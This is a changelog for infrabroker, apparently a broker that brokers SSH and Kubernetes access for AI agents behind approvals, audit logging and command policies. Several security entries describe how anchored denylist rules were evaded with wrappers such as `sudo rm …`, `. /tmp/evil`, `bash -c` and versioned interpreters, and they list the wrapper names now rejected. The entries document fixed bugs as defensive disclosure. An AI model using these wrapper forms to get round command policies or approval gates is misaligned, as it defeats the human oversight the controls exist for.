  /v1/approvals field list, and `broker-ctl approval list` and the Teams facts
  rendered such a request like one with no end user. API.md now lists it,
  `approval list` prints `user=(stripped)`, and the Teams card adds an explicit
  End user fact.
- **Prose names `infrabroker serve-mcp` / `serve-mcp-http` instead of the
  deprecated wrappers (#656)** — USAGE, ARCHITECTURE and OPERATIONS, and the
  engine.go doc comments that surface in the generated config reference, still
  named `cmd/mcp-broker` and `cmd/mcp-broker-http` as the frontends (#569 fixed
  only the generated banners). They now name the `infrabroker serve-mcp` and
  `serve-mcp-http` subcommands, as README does; `docs/reference/config.md` is
  regenerated.
- **HANDOFF repository tree matches the code again (#657)** — the tree in
  docs/HANDOFF.md was missing `cmd/infrabroker`, `approval-bridge`,
  `infrabroker-shim` and eight `internal` packages (bridge, brokermain, initcmd,
  k8s, monitor, redact, sealed, statedb), presented the deprecated `mcp-broker`,
  `mcp-broker-http` and `broker` binaries as frontends, and omitted the ca agent
  backend. All are corrected.
- **Docs name the control plane's fail-closed audit behaviour (#652)** —
  THREAT_MODEL gap 9 listed only the signer and the broker, API.md had no `503`
  row for `POST /v1/approvals/{id}`, and the OPERATIONS metrics row attributed
  `audit_blocked_total` to two services. All three now say that an allow
  decision or a grant the control plane cannot record answers `503 "audit log
  unavailable"`, that the decision is already in memory while the credential
  stays withheld, and that a deny is best-effort.
- **Deploy upgrade notes mention the control-plane `state_db` schema bump
  (#546)** — the #451 change migrates `state.db` to schema v2; `deploy/README.md`
  now says to back it up before upgrading (a downgrade refuses to start on the
  migrated file) and that approvals pending at upgrade time read as not
  stripped.
- **USAGE intro no longer says the `k8s_*` tools are registered per caller
  (#460)** — it claimed they appear when a cluster is "visible to the caller";
  `HasK8sClusters` asks "is any cluster configured" with nil groups, once at
  broker start, for the whole process. The intro now matches §10, which (with
  OPERATIONS §2.1 and the ARCHITECTURE surface bullet) spells out the
  consequences: restart the broker after adding the first cluster (the hot
  reload refreshes the cluster cache but does not register the tools, nor
  remove them after the last cluster goes away), and on the HTTP frontend every
  caller is offered the tools whenever any cluster exists — one outside all
  cluster groups just gets an empty `k8s_list_clusters`.
- **Compose demo README describes the control plane (#536)** — the demo's
  own README listed only the signer, sshd and broker although `compose.yaml`
  has run a `control-plane` service since the approval demo landed and
  `docs/CONTAINERS.md` already tables it (#478). The README now has a service
  table naming it as the approval gate + behaviour guardrails in front of the
  signer and the broker's signer endpoint (`127.0.0.1:7443` mTLS approvals
  API + UI, `:9170` monitor), explains that it holds no CA key and gates
  `require_approval` commands with the four-eyes guard, and points at
  `prompt-injection-demo.sh` as the scenario that exercises it; the
  demo-not-production framing is unchanged.
- **Monitor startup log names `/readyz` (#535)** — `monitor.Serve` announced
  the listener as `(/healthz, /metrics)` although `Mux()` has served `/readyz`
  (readiness, #213) alongside them since #440 documented it everywhere else;
  the log line now reads `(/healthz, /readyz, /metrics)`.
- **`broker-ctl` top-level usage and `cli.md` show `policy recommend`'s
  verification requirement (#537)** — #454 made `policy recommend` require
  `--key <audit seed>` or an explicit `--unverified`, and the subcommand's own
  usage says so, but the binary's top-level usage block (the source of
  `docs/reference/cli.md` via docgen) still read `policy recommend --audit <f>
  [filters]`, so `broker-ctl help` and the reference page only revealed the
  requirement when the command errored. The line now reads `policy recommend
  --audit <log> (--key <seed>|--unverified) [--host h] [--since t]
  [--min-count n] [--json]` and `cli.md` is regenerated.
- **In-chat approvals are audited `approval_granted` / `approval_declined`,
  not `self_approved` (#473)** — USAGE §2 and OPERATIONS §4 (*In-conversation
  approval opt-in*) said each in-chat approval "is audited `self_approved`",
  but the broker records `approval_granted` / `approval_declined` with
  `approved_via=elicitation` (`AuditApprovalGranted` / `AuditApprovalDeclined`,
  documented in API.md), and `self_approved` is a supplementary marker the
  signer's HTTP sign handler writes to the **signer** log in remote mode only —
  a local-mode (`ca_key`) broker honours the approval with no `self_approved`
  record anywhere, so `broker-ctl audit show --outcome self_approved` on the
  broker log found nothing. Both passages now name the broker outcomes and
  qualify `self_approved` as the remote-mode signer-log marker.
- **Deploy checklist and deploy skill stop asking for a `redact` block (#477)**
  — since #400 an absent `redact` block already selects the built-in rules
  (`broker-ctl doctor` passes it as "redact enabled"); the only WARN is
  `disable_defaults` with no `patterns`. The deploy/README production
  checklist and `.agents/skills/deploy/SKILL.md` now state the default-on
  semantics and the zero-rule WARN condition, and suggest `patterns` for
  site-specific secret shapes, instead of telling operators to add a block
  that changes nothing.
- **CONTAINERS.md compose-demo table lists the control plane (#478)** — the
  services table named `pki-init`, `signer`, `sshd` and `broker` but not the
  `control-plane` service that `compose.yaml` defines (`127.0.0.1:7443` mTLS
  approval API + UI, `:9170` monitor) and that the same page's approval /
  live-fire walkthrough relies on ("the broker points at the bundled control
  plane"). The row is added, and the "see the Quickstart" link now points at
  `QUICKSTART.md` instead of the landing page.
- **File transfer × command_policy stated correctly (#467)** — THREAT_MODEL
  §12 said the `head -c` transfer form "must match an allow pattern; a
  denylist alone does not constrain the read", the `ssh_put_file` description
  told the model the transfer command "must also be allowed by the policy",
  and USAGE §9.3 implied an allowlist pattern could admit transfers. In fact
  `resolveCommandPolicy` does not special-case transfers and the
  `cat > 'path'` / `head -c N < 'path'` forms carry a file redirect that
  `shell_parse` (the default) rejects, so on a host with **any** restricting
  policy (allowlist, denylist or `require_approval`-only) every transfer is
  denied in enforce mode and no allow pattern changes that; only hosts whose
  policies all set `shell_parse: false` can allowlist the transfer forms. All
  three places (plus `ssh_get_file`, which said nothing) now say so
  (`docs/reference/mcp-tools.md` regenerated) and
  `TestResolveFileTransferCommandPolicy` locks the behaviour in. Related:
  API.md's kill-switch "enforcement points" sentence said a frozen *subject*
  is rejected at `GET /v1/hosts`, but `handleHosts` checks only the caller
  (peer / `on_behalf_of` CN) — an `end_user` freeze bites at `/v1/sign`
  only.
- **Restart-required list matches what `reload()` re-reads (#481)** —
  deploy/README, OPERATIONS §3 and the deploy skill said only `listen`, TLS
  material and `audit_log` need a restart, but `cmd/signer` `reload()` swaps
  only the policy state (hosts, callers, command policies, CA keys, clusters,
  `max_ttl_seconds`, `envelope_key`), `reload_callers`, `trusted_forwarders`,
  `sign_rate_limit_per_min` and `end_user_oidc`; `redact`, `state_db`,
  `monitor_listen`, `auto_reload_seconds`, `audit_key` / `audit_fail_mode` and
  `max_grant_ttl_seconds` are read once at startup, so editing them without a
  restart silently kept the old value. All three places now list them.
- **ssh-agent/HSM named as production CA custody everywhere AKV was (#479)** —
  `examples/compose/README.md`, the `examples/compose/compose.yaml` header
  comment and the README feature-matrix cell "HSM/KMS for CA key" still
  presented Azure Key Vault as the only hardware/production custody, omitting
  the `agent` backend (#122) that deploy/README and CONTAINERS.md already
  list (same class as #160/#316/#325/#373). All three now say "Azure Key Vault
  or ssh-agent/HSM".
- **CONTRIBUTING.md describes the flow the repo actually follows (#480)** —
  the Branches / Versioning / Procedure sections still prescribed a tag per
  commit on `main`, a minor bump per merge, direct-to-`main` docs commits, a
  `Co-Authored-By` trailer and a `## [vX.Y.Z]` CHANGELOG heading before every
  commit — a new contributor would have tagged per commit and written
  per-commit version headings. They now state the real rules: every change is
  a PR against protected `main` (required `build` / `govulncheck` / `check`),
  Conventional Commits with no assistant-attribution trailer, work accumulates
  under `## [Unreleased]`, and releases are semver-by-content via a
  `release/vX.Y.Z-changelog` PR plus an annotated tag per
  `.agents/skills/release/SKILL.md`.
- **`infrabroker` usage lists the `init` flags `--import-ssh-config` and
  `--register-mcp` (#444)** — the in-binary help showed only
  `init [--dir .] [--force]` while `internal/initcmd` also accepts
  `--import-ssh-config` and `--register-mcp` (both documented in README and
  OPERATIONS); the usage line now names them.
- **Config reference gains the `callers.<cn>` table (#445)** —
  `docs/reference/config.md` had sections for `hosts.<name>`,
  `command_policy`, `ca_keys.<name>`, `kubernetes.clusters.<name>`… but
  `callers.<cn>` appeared only as the `signer.CallerTable` row, so
  `allowed_groups`, `self_approve` and `require_verified_end_user` (the
  four-eyes waiver and the signer-side OIDC re-validation switch,
  `internal/signer/signer.go` `CallerPolicy`) had no reference entry and
  surfaced only inside other fields' comments. docgen now renders
  *Caller policy (`callers.<cn>`)* from the struct (with a doc comment on
  `allowed_groups`), and `genCLI` strips the `exit status 1` trailer `go run`
  appended to the captured usage text in `docs/reference/cli.md`.
- **control-plane unit header no longer says approvals are lost on restart
  (#434)** — `deploy/systemd/infrabroker-control-plane.service`, installed
  verbatim on the operator's host, still said "Approval/behaviour state is
  in-memory: a restart clears pending approvals", contradicting `state_db`
  (`control-plane.json`, deploy/README §state) which persists pending and
  approved-but-uncollected approvals across restarts. The comment now says
  approvals survive a restart when `state_db` is set (recommended
  `/var/lib/infrabroker/control-plane/state.db`) and that only the behaviour
  baseline is in-memory by design.
- **Audit-outcome inventories complete again (#476)** — the API.md
  `Outcome values` table lacked the signer's `end_user_unverified`,
  `frozen_denied`, `self_approved`, `frozen` / `unfrozen`, `policy-read` /
  `policy-read-denied`, the broker's `session_killed`, `file_put` / `file_get`
  and the control plane's `denied`, `error` and `approval-learn-refused` —
  exactly the outcomes an operator greps for during a kill-switch or identity
  incident (regression of the #12/#47 class). Every `Outcome:` literal in
  `cmd/` and `internal/` now has a row with service and meaning, and the
  USAGE §7.2 broker/signer outcome lists are complete (with a kill-switch
  example) and point at the API.md table for the control-plane set.
- **`/readyz` documented; endpoints.md lists the monitoring listener (#440)** —
  the readiness probe shipped in #213 was mentioned only in this changelog:
  docgen scanned just `cmd/signer`, `cmd/control-plane` and
  `internal/brokermain`, so `docs/reference/endpoints.md` ("every route
  registered across the services") had none of `/healthz`, `/readyz`,
  `/metrics`, and the API.md / OPERATIONS.md monitoring tables and the three
  `monitor_listen` field comments (→ `docs/reference/config.md`) listed only
  `/healthz` and `/metrics`. docgen now also scans `internal/monitor`
  ("Monitoring listener (every service)"), both tables gain the `/readyz` row
  (`200 ready` once the main listener binds, `503 not ready` before that and
  during drain) and the field comments name all three routes.
- **deploy/README Contents table lists `vector.example.toml` (#435)** — the
  table named six files but `make dist` ships the whole `deploy/` directory,
  so operators unpacking the tarball found an undocumented
  `deploy/vector.example.toml` (the reference Vector config
  docs/OPERATIONS.md § *Exporting the audit log to WORM / SIEM* points at).
  The table now has its row.
- **deploy/README pre-rename migration rewrites the signer's state-dir config
  (#430)** — the ssh-broker → infrabroker runbook only rewrote
  `/etc/infrabroker/*.json`, but the signer config has lived at
  `/var/lib/infrabroker/signer/signer.json` since before the rename, so it kept
  its `/etc/ssh-broker/pki/...` and `/var/lib/ssh-broker/...` paths, the signer
  failed fail-closed at startup and the documented `grep` (which never looked
  under `/var/lib`) reported no hits. The `sed` and the verification `grep` now
  cover `/var/lib/infrabroker/signer/signer.json`, with a note that the signer
  config lives in the state dir.
- **THREAT_MODEL Summary matches the shipped sealed exec (#474)** — the Summary
  row *Compromised agent, sessions* still said the host-enforced guarantee
  "remains one-shot only" and the closing paragraph called sealed exec a
  "designed" control, pre-v3.0.0 wording that under-claimed a shipped control
  the same file's gap #1 documents as an opt-in mitigation (sibling of #336,
  which fixed SECURITY.md only). The row now reads *Partial / host-enforced
  opt-in* — broker-preflighted `ssh_session_exec` by default, `sealed_exec` +
  `infrabroker-shim` host-enforced on the hosts that opt in — and the closing
  paragraph says gap #1 is closed for sealed hosts and gap #3 (KRL) remains the
  open item.
- **README Security paragraph no longer lists "secrets logged verbatim" as a
  non-goal (#475)** — audit redaction has been on by default since v3.1.3
  (#400; THREAT_MODEL gap #8, SECURITY § *Redaction is best-effort*,
  `broker-ctl doctor` reports `redact enabled` with no `redact` block), so the
  README under-claimed a shipped control (same class as #219). Default-on secret
  redaction now sits with the layered controls, the non-goal is the honest one
  — best-effort regex matching, not a guarantee — and the sessions clause is
  qualified with "unless the host opts into `sealed_exec`".
- **ASP's workload token carries `groups`; the sandbox recipe sets
  `groups_claim`.** ASP's ADR-0020 adds a `groups` claim to the workload token:
  the owner's IdP groups as captured when the sandbox was created (verbatim, a
  snapshot, never an empty list; absent on an ownerless sandbox, and the guest
  cannot set it). OPERATIONS § *Per-agent identity: an ASP sandbox workload
  token* and SANDBOX.md (token, config, *Honest limits*, checklist) replace
  "no `groups_claim`, per-user RBAC off" with `"groups_claim": "groups"`, so
  the signer's per-user RBAC applies per sandbox; an ownerless sandbox (API
  key, open lab) has no claim and is rejected with 401, the intended
  fail-closed outcome; revoking an owner's IdP membership means destroying
  their sandboxes; a control plane older than ADR-0020 mints no claim, so with
  `groups_claim` set every token from it is rejected. `TestASPWorkloadToken`
  and `lab/run_asp_oidc_lab.sh` mint the toy token with `groups` and run the
  frontend with `groups_claim`, including the rejection of a token without it.
- **deps skill covers the docker Dependabot ecosystem (#553)** —
  `.agents/skills/deps/SKILL.md` said Dependabot ran two ecosystems and its
  diff-scope rule would have refused every base-image digest bump the docker
  ecosystem (#436) opens, leaving the pin stale. It now names the three
  ecosystems, allows a docker PR to touch only the `@sha256` digest of the
  `FROM` lines in `Dockerfile` and `contrib/glama/Dockerfile` (same image and
  tag), and makes the review step confirming the digest is the current
  multi-arch index of `gcr.io/distroless/static-debian12:nonroot`.
- **audit skill treats the base-image digest pin as an invariant (#554)** — the
  Distribution & containers section still called digest-pinning the distroless
  base "a reasonable hardening finding, not a blocker", although #436 shipped
  the pin and a docker Dependabot ecosystem to keep it current. The skill now
  states the invariant: the `FROM` stays digest-pinned (multi-arch index) in
  both `Dockerfile` and `contrib/glama/Dockerfile`, and the docker Dependabot
  entry keeps covering both directories; a tag-only `FROM`, mismatched digests
  or a dropped entry is a regression. `.claude/skills/audit/SKILL.md` is the
  same file via the `.claude/skills` symlink.
- **USAGE §7.2 signer outcome inventory lists `error` (#555)** — the `broker-ctl
  audit show --outcome` cheat sheet omitted the signer's `error` outcome,
  emitted when the policy allowed the intent but the CA backend (#465) or the
  k8s token mint (#455) failed; API.md's outcome table already documented it.
  The list now includes it.
- **API.md documents the control-plane relay of a signer 5xx (#556)** — the
  control-plane `POST /v1/sign` `502` row and the control-plane `error` audit
  outcome only covered "no certificate in the signer response" and "signing
  after an approval failed". Since #455 the direct forward path relays any
  signer `5xx` (CA-backend failure #465, k8s token-mint failure #455, outage) as
  `502` with the signer's generic message and audits `error`, not `denied`, so
  the broker classifies it as it would talking to the signer directly; both the
  status row and the outcome meaning now say so.
- **API.md `POST /v1/approvals/{id}` table matches the #451 learn refusal
  (#557)** — the endpoint's `400` row only named `learn` without `ttl_seconds >
  0`, and its inline audit-outcome list lacked `approval-learn-refused` and
  `self-approval-rejected`, contradicting the prose above it and the outcome
  table below. The `400` row now covers `learn` on a request whose `end_user`
  was stripped (audited `approval-learn-refused`, request stays pending, plain
  approve still works) and the inline list names both outcomes.
- **ARCHITECTURE states the wrapper gate's real reach for `hash` and
  `mapfile`/`readarray` (#558)** — the command-hiding-wrapper paragraph named
  `hash -p` and `mapfile -C`, but the gate matches `argv[0]` alone, so plain
  `hash`, `hash -r`, `mapfile arr` and `readarray` are rejected as well. The
  text now says `hash`, `mapfile`/`readarray` in any form and explains why, so
  an operator does not expect the option-less forms to pass.
- **Pre-rename runbook globs run under root (#587)** — the "Upgrading from
  ssh-broker" steps in `deploy/README.md` used `sudo sed -i ... *.json` and
  `sudo chown ... pki/signer/*`, but the glob was expanded by the operator's
  unprivileged shell, which cannot list the 0750 root/service-owned directories:
  the literal pattern went through, only `signer.json` was rewritten and the
  verification `grep -r` (no sudo) printed a false "no hits" on Permission
  denied. The globs now run via `sudo sh -c`, the grep under `sudo`, and the
  runbook says to expect no output and no permission errors.
- **`user_claim: azp` advice scoped to agent-only frontends (#585)** —
  OPERATIONS "Per-agent identity" recommended `azp` without saying the verifier
  applies the one claim to every token: on a frontend shared with
  authorization-code (human) logins, `azp` is the application's client id, so
  every human using that client would share one audit identity, cert `user=` and
  freeze subject. The section now says `azp` is right only on a frontend
  dedicated to client_credentials agents; mixed populations need a separate
  frontend/`oauth` block per population or a claim that is per-identity on both
  flows (e.g. Keycloak `preferred_username`).
- **Example configs: `redact` absent = built-in defaults, full signer restart
  list (#588)** — `signer.example.json`, `config.example.json` and
  `control-plane.example.json` (the files the installer seeds) still said the
  `redact` block "Absent = disabled", contradicting the #400 default-on
  behaviour that README, deploy docs and `docs/reference/config.md` already
  describe. The comments now say absent = the built-in default patterns and show
  the explicit opt-out (`{"disable_defaults": true, "patterns": []}`); the
  signer example's "requires a restart" sentence carries the full #481 list
  (`audit_key`, `audit_fail_mode`, `redact`, `state_db`, `monitor_listen`,
  `max_grant_ttl_seconds`, `auto_reload_seconds`).
- **Example configs cover the five undocumented knobs (#589)** —
  `config.example.json` gained `hosts_refresh_seconds` (300),
  `revocation_poll_seconds` (10 — the kill-switch latency for a live session),
  `approval_via_elicitation` (false; waives four-eyes, needs the caller's
  `self_approve`) and `session_recording_strict` (false), and
  `control-plane.example.json` gained `audit_fail_mode` ("closed"), each with
  the struct documentation as a comment. They were in `docs/reference/config.md`
  but not in the files the installer seeds, and the ExampleConfig tests only
  catch unknown keys; as real keys they are now drift-checked too.
- **Audit-log shipper: how to run it under the unit permissions (#590)** —
  `deploy/vector.example.toml` and OPERATIONS "Exporting the audit log" told
  operators to tail the file with a sidecar, but the units create the log
  `0600`/service-owned inside a `0750` state dir with `UMask=0077`, so a shipper
  under its own uid (Debian/RPM Vector runs as `vector`) gets `EACCES` on every
  glob and `vector validate` does not notice. Both now say: run the shipper as
  the service user (a `[Service] User=infrabroker-<svc>` drop-in, one instance
  per service) or as root with the directory bind-mounted read-only — and never
  widen the log mode.
- **`broker-ctl` usage and `docs/reference/cli.md` list `audit verify --all`,
  `freeze`/`session kill --volatile`, `policy grant --caller/--end-user` and
  every remote command (#568).** The top-level usage omitted the cross-segment
  `--all` integrity check, the memory-only-freeze `--volatile` opt-in and the
  grant scoping flags, and its client-parameters note (mirrored in OPERATIONS
  §4) named only `reload`, `policy`, `approval` and `host list --remote`
  although `cluster list`, `freeze`, `unfreeze`, `revocations` and `session
  kill` resolve the signer target through the same client-config precedence.
- **Reference pages name the `serve-mcp` frontends, describe every
  `end_user_oidc` key and cover `broker-ctl.json` (#569).** `mcp-tools.md` and
  the OAuth section of `config.md` still named the deprecated `cmd/mcp-broker` /
  `cmd/mcp-broker-http` wrappers instead of `infrabroker serve-mcp` /
  `serve-mcp-http`; the eight `end_user_oidc` keys had empty descriptions (now
  mirroring the broker `oauth` block, incl. the `0 = no limit` / `0 = 1-minute
  default` semantics of the two second counts); and the shipped
  `broker-ctl.json` client parameters file had no section (its `signer` /
  `control_plane` targets and `url`/`cert`/`key`/`ca` fields are now documented
  from the structs).

## [v3.1.3] - 2026-09-08

Security and correctness audit: signed-audit input gates, session cert-expiry
gate, AKV key pinning, mTLS clientAuth EKU, redaction default-on, plus
release-pipeline hardening and docs.

### Security
- **Audit redaction is now ON by default (#400)** — with no `redact` block, the
  built-in default patterns apply on the broker, signer and control plane
  persistent/outbound sinks. A compromised broker could previously plant
  broker-chosen fragments in the signed log's `Err`/`Warning` fields, which
  were stored verbatim unless the operator opted in. To run with no rules at
  all: `"redact": {"disable_defaults": true, "patterns": []}` (the
  `broker-ctl doctor` zero-rule warning still flags that choice).
- **Unvalidated host kept out of the signed audit log (#394)** — `req.Host`
  joined the `/v1/sign` charset gate and `safeAuditHost` guards every
  pre-policy denial / PathValue fallback into `Entry.Host`: a compromised
  broker could previously stuff a 64 KiB client-chosen string into the
  tamper-evident log's Host field.
- **Sessions refuse to run past certificate expiry (#395)** — `checkoutOwned`
  now rejects an expired-cert session instead of waiting for the reaper's
  30s tick on an authenticated connection (#225's busy force-close is
  unchanged).
- **mTLS caller identity requires the clientAuth EKU (#399)** — a cert of the
  same client CA with a colliding CN but a non-client key usage (serverAuth,
  code signing) was enough to satisfy CN-based RBAC. Leaves without any EKU
  extension (plain lab certs) keep working.
- **AKV signer refuses to start unpinned (#398)** — if `key_version` is unset
  and the returned KID carries no version segment, construction now fails
  instead of silently resolving "latest" per call (post-rotation desync →
  sshd rejects every cert).
- **ssh_put_file bounds content before base64 decoding (#396)** — the stdio
  frontend previously materialized an arbitrary-size request body before the
  engine's `file_transfer_max_bytes` gate.

### Fixed
- **Slack approval-bridge drops decisions after shutdown (#402)** — a click
  arriving after the bridge exited could wedge the socket-mode goroutine
  forever on a full decisions buffer.
- **Session recording counts only persisted bytes (#403)** — failed/partial
  writes no longer inflate the written counter and trip the size cap early.

### Internal
- **Bump toolchain to go1.26.6** — fixes GO-2026-6218 (net/url), GO-2026-6091
  (html/template) and GO-2026-6090, all reachable from the binary.
- **Bump `golang.org/x/crypto` to v0.56.0** — fixes GO-2026-6353 and
  GO-2026-6354 (DoS via deadlocked undecided SSH channel), both reachable
  from `internal/ssh/run.go`. Pulls `x/net` (indirect) to v0.57.0 and
  `x/text` to v0.41.0.
- **All workflow actions pinned to commit SHAs (#397)** — the release
  workflow ran mutable-tag actions with `contents: write` /
  `packages: write` / `id-token: write`.

### Documentation
- **freeze kinds scoped (#404)** — only caller/end_user freezes gate new
  issuances on the signer; session_id/serial freezes are broker-side session
  kills (next revocation poll), documented in the code header and OPERATIONS.
- **THREAT_MODEL residuals for dry-run and file transfers (#405)** — dry-run
  `reason_code` / `MatchedRule` is a policy oracle for any broker caller, and
  `allow_file_transfer=true` is an arbitrary read of whatever the host's SSH
  user can open; both documented as accepted residuals with operator
  guidance.

## [v3.1.2] - 2026-08-13

Security and correctness audit: remaining command-hiding wrappers, reload
vs policy-mutation race, installer mode/`--bindir` healing, k8s dry-run
classification, and docs drift.

### Security
- **Command-policy shell_parse rejects sudo/su/source wrappers (#371)** — the
  #352 wrapper set missed the privilege wrappers this product uses for
  elevation (`sudo`, `su`, `doas`, `pkexec`, `runuser`, `sg`), the eval-class
  source builtins (`.`, `source`), and a few remaining wrappers/interpreters
  (`script`, `watch`, `awk`/`gawk`/`nawk`/`mawk`). With `shell_parse` on, an
  anchored denylist or `require_approval` (`^rm `) was dodged by `sudo rm …`
  or `. /tmp/evil`. Those names are now rejected at parse time (fail-closed),
  the same way `bash -c` / `env` / `eval` already are. Prefer the `sudo`
  intent flag over putting `sudo` in the command; denylist remains
  best-effort against unknown path/alias tricks.
- **Command-policy wrapper gate matches versioned interpreters (#377)** —
  the exact-basename map still allowed `python3.12 -c`, `ash -c`, and
  `/usr/bin/time rm` past an anchored `^rm ` deny. Interpreter families
  now match a trailing version suffix (`python3.12`, `ruby3.2`, `node18`);
  `ash` and `time` join the wrapper set. Hyphenated helpers
  (`python3-config`) stay unmatched.
- **reload() holds writeMu for the whole read+build+swap (#378)** — a
  SIGHUP or auto-reload that started on an older `signer.json` could
  finish after a concurrent policy DELETE and swap memory back to the
  wide snapshot. Disk stayed narrow; the live signer did not. Reload now
  takes the same lock as `mutateAllow`.
- **install.sh heals `*.env` and `broker-ctl.json` modes on re-run (#381)** —
  service JSON was already converged to `0640`, but an existing
  `signer.env` / `control-plane.env` / `mcp-http.env` (AZURE_*, OIDC,
  webhook tokens) and `broker-ctl.json` were left as-is. A `0644` env
  file is readable by every `infrabroker-*` user via the shared group.
  Re-run now sets env files to `0600 root:root` and `broker-ctl.json` to
  `0640 root:infrabroker`. Empty env files are still not created.

### Fixed
- **k8s dry-run projects MatchedRule and stops leaking the regex in Reason (#379)** —
  a Kubernetes dry-run denial discarded the policy result, so
  `reason_code` was always the fallback `denied` and `Reason` embedded
  `command_policy (deny:<regex>)`. Dry-run now carries `MatchedRule` like
  SSH and uses a generic Reason for policy denials.
- **install.sh `--bindir` rewrites unit ExecStart (#382)** — binaries
  went to `$BINDIR` but the shipped systemd units still exec
  `/usr/local/bin/…`. A non-default `--bindir` now rewrites `ExecStart`
  to match.

### Documentation
- **THREAT_MODEL gap #1 names the cert-TTL session cap (#372)** — the
  "Mitigation today" paragraph still said the certificate TTL does not
  bound an open session (pre-#124 wording). It now matches USAGE: the
  broker reaper closes a session at cert expiry, idle timeout, or
  `session_max_seconds`, whichever comes first.
- **README Multi-CA names the ssh-agent backend (#373)** — the feature
  table still said "local PEM or Azure Key Vault" and linked a stale
  ARCHITECTURE anchor. It now lists PEM / AKV / ssh-agent/HSM and points
  at the current Multi-CA heading.
- **API.md runtime grants persist when `state_db` is set (#380)** — the
  grant section and the signer mux comment still said grants are
  memory-only and die on restart. They persist with `state_db` and expire
  on TTL or revoke.

## [v3.1.1] - 2026-08-12

Security and correctness audit fixes: shell-wrapper command-policy bypass,
kill-switch durability, k8s response caps, bridge pending-only posts, and
static installer builds — plus skill/demo doc accuracy.

### Security
- **Command-policy shell_parse rejects command-hiding wrappers (#352)** — with
  `shell_parse` on (the default), denylist and `require_approval` rules that
  anchor on the real binary (e.g. `^rm `) could be dodged by wrapping it:
  `bash -c 'rm …'`, `env rm …`, `timeout 1 rm …`, `python3 -c '…'`, and the
  same class of pure wrappers/interpreters. `extractCommands` only saw the outer
  CallExpr, so the policy under-matched the same way inline env assignments and
  quoting once did (#175, #277, #308). Those wrappers are now rejected at parse
  time (fail-closed). Prefer allowlist for production; denylist remains
  best-effort against unknown path/alias tricks.
- **Freeze Add enforces kill switch even if durability checkpoint fails (#353)** —
  after a successful freeze INSERT, a failed `wal_checkpoint(FULL)` used to
  return an error without updating the in-memory set, so `/v1/sign` kept
  admitting the subject while the operator saw a freeze failure. Memory is now
  updated before the checkpoint; a durability failure still freezes the process
  (and still revokes grants) and surfaces `ErrFreezeNotDurable`.
- **Freeze grant revocation is all-or-nothing (#354)** — `RevokeForSubject`
  deleted grants one-by-one and stopped on the first state-db error, so a
  partial revoke left residual subject-scoped grants that re-widened policy
  after unfreeze. Matching grants are now deleted in one transaction (memory
  untouched on failure), and unfreeze re-sweeps residual grants as defense in
  depth.

### Fixed
- **Kubernetes client fails closed on oversized API responses (#355)** — a 2xx
  body larger than the read cap (4 MiB get/list/apply; 512 KiB logs) was
  silently truncated and returned as success, so truncated lists/secrets/logs
  looked complete to the model. The client now reads one byte past the cap and
  errors when exceeded.
- **Approval-bridge posts only pending approvals (#356)** — after a bridge
  restart the dedupe map is empty, and `GET /v1/approvals` returns decided
  requests too, so already-approved/denied items were re-posted to chat.
  Non-pending statuses are now skipped.
- **`make build`/`make dist` set `CGO_ENABLED=0` (#357)** — goreleaser archives
  were static while the installer tarball from `make dist` used default CGO
  (glibc-dynlinked when a C compiler is present). The Makefile now exports
  `CGO_ENABLED=0` (and `-trimpath`) to match goreleaser.

### Documentation
- **Deploy skill: callers default-deny and agent CA custody (#358)** — the
  deploy skill no longer requires an empty `callers._default` (obsolete after
  v2.0.0) and documents the `agent` (ssh-agent/HSM) CA backend alongside
  `akv` and `pem`.
- **Demo docs: stop claiming "nothing to steal" on a shared volume (#359)** —
  `broker.json` has no `ca_key` (process isolation), but the compose volume
  still exposes `pki/ssh_ca` to uid 65532. CONTAINERS, compose, pki-init, and
  the prompt-injection demo now say so and name agent/AKV for production.
- **Audit skill distribution invariants (#360)** — skill text now matches nine
  goreleaser/Makefile builds, a seven-binary image (deliberately omitting
  bridge+shim), and the demo's real allowlist/approval posture.

### Internal
- **Dependabot go-minor-patch** — `modernc.org/sqlite` and related transitive
  bumps (#350, #351).

## [v3.1.0] - 2026-08-03

Sealed-exec ops: host installer, no-downtime envelope-key rotation, and sudoers-
friendly elevation — plus security fixes for approve-and-learn/freeze, audit
token forgery on file transfer, command-policy backslash escapes, and
broker-ctl path resolution.

### Added
- **Sealed-exec host deployment: `deploy/install-shim.sh` (#291)** — sealing a
  host stopped being a hand-assembled procedure. One idempotent script, run as
  root on a managed target, installs the `infrabroker-shim` verifier, pins the
  envelope public key at `/etc/infrabroker/envelope.pub`, and creates the
  single-use nonce store at `/var/lib/infrabroker-shim/nonces` as
  `1770 root:infrabroker-shim` — group-writable so each SSH account can *claim* a
  nonce, sticky so none can *delete* another's claim and re-open the replay
  window. `--check` re-verifies a host and changes nothing. It installs no daemon,
  no unit and no service user: `install.sh` still owns the service hosts.

  It also fixes a trap that would have made sealed exec fail closed on most
  Debian/Ubuntu hosts: the certificate's force-command is the **bare** name
  `infrabroker-shim`, and sshd runs it through a NON-login shell, so
  `/etc/profile` is never sourced and PATH is sshd's compiled-in default —
  `/usr/bin:/bin:/usr/sbin:/sbin` on Debian/Ubuntu, which does **not** contain
  `/usr/local/bin`. The script symlinks the shim into `/usr/bin`, the one
  directory on that default across distro families.

- **`broker-ctl envelope pubkey --seed <file>` (#291)** — prints the sealed-exec
  envelope public key for a seed, offline. The signer only ever logs the key it is
  *currently* using, which is enough to pin a host initially but not to rotate: a
  no-downtime rotation has to pin the INCOMING key on every host **before** the
  signer switches to it, and until this command nothing had printed it.

- **Envelope-key rotation without downtime (#291)** — `/etc/infrabroker/envelope.pub`
  now accepts **more than one key**, one base64 line each, with `#` comments and
  blank lines allowed; a host that pins the outgoing and the incoming key together
  keeps working while the signer is switched over, and the switch stays reversible
  until the old key is retired. The shim re-reads the file on every command, so
  each step applies immediately — no restart, no signal. Parsing is strictly
  fail-closed: any malformed line rejects the whole file and a file with no key is
  an error, because skipping bad lines would let one corrupted byte in the newly
  appended key silently leave the host trusting only the outgoing one. Single-key
  files — every host deployed before this — keep working unchanged.

  **Version skew:** a shim older than v3.1.0 reads the file as a single key and
  fails closed on two lines. Upgrade the shim on every sealed host *before*
  appending a second key. Runbook, including the emergency path, in
  `docs/OPERATIONS.md` § 2.2.

### Changed
- **Sudoers-friendly elevation: simple commands run as a direct sudo argv (#306)** —
  an elevated command with no shell semantics (one statement, statically-known
  words) is now executed as `sudo -n -- systemctl restart nginx.service` instead
  of `sudo -n -- /bin/sh -c '…'`, so the host's least-privilege sudoers rule is
  the natural `deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart nginx.service`,
  mirroring the `command_policies` string. Anything else keeps the `/bin/sh -c`
  wrapper unchanged: pipes, sequences, redirects, env assignments, expansions,
